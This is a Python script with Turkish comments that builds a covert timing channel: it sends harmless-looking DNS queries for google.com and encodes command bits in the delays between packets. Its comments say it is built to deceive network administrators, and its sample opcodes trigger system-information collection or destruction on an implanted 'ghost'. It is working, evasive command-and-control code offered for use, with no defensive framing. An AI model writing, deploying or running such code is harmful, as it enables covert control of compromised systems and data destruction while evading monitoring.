import socket
import time
import sys

# --- Operasyonel Parametreler ---
TARGET_IP = "127.0.0.1"  # Hedef sistemin IP adresi
DNS_PORT = 53            # Kamuflaj için standart DNS portu
IAT_THRESHOLD = 0.012    # 12ms: '1' ve '0' ayrımı için kritik eşik
SYNC_PREAMBLE = 0xDEADBEEF # Senkronizasyon anahtarı

def craft_dns_packet():
    """
    Meşru görünümlü bir DNS Query paketi oluşturur.
    Ağ yöneticileri sadece 'google.com' sorgusu yapıldığını görür.
    """
    # Transaction ID (0x1234), Flags (Standard query)
    header = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    # Query: google.com
    query = b"\x06google\x03com\x00"
    # Type A, Class IN
    footer = b"\x00\x01\x00\x01"
    return header + query + footer

def send_bit(sock, bit):
    """
    Zamanlama Modülasyonu (IAT):
    - '1' Biti: Belirlenen eşik değeri kadar bekler.
    - '0' Biti: Beklemeden gönderir.
    """
    if bit == '1':
        time.sleep(IAT_THRESHOLD)
    else:
        time.sleep(0.002) # Doğal ağ gürültüsü taklidi
    
    packet = craft_dns_packet()
    sock.sendto(packet, (TARGET_IP, DNS_PORT))

def transmit_command(opcode):
    """
    Veriyi bit düzeyinde parçalar ve zamanlama ile enjekte eder.
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # 1. Senkronizasyon (Preamble)
    print(f"[*] Senkronizasyon başlatılıyor: {hex(SYNC_PREAMBLE)}")
    bits = bin(SYNC_PREAMBLE)[2:].zfill(32)
    for b in bits:
        send_bit(sock, b)
    
    # 2. Komut (Opcode)
    print(f"[>] Komut iletiliyor: {hex(opcode)}")
    bits = bin(opcode)[2:].zfill(8)
    for b in bits:
        send_bit(sock, b)
        
    sock.close()
    print("[+] Enjeksiyon tamamlandı. Hayalet tetiklendi.")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Kullanım: python3 chronos_injector.py <opcode>")
        print("Örnek: 0xA1 (Sistem Bilgisi), 0xFF (İmha)")
        sys.exit(1)
    
    cmd = int(sys.argv[1], 16)
    transmit_command(cmd)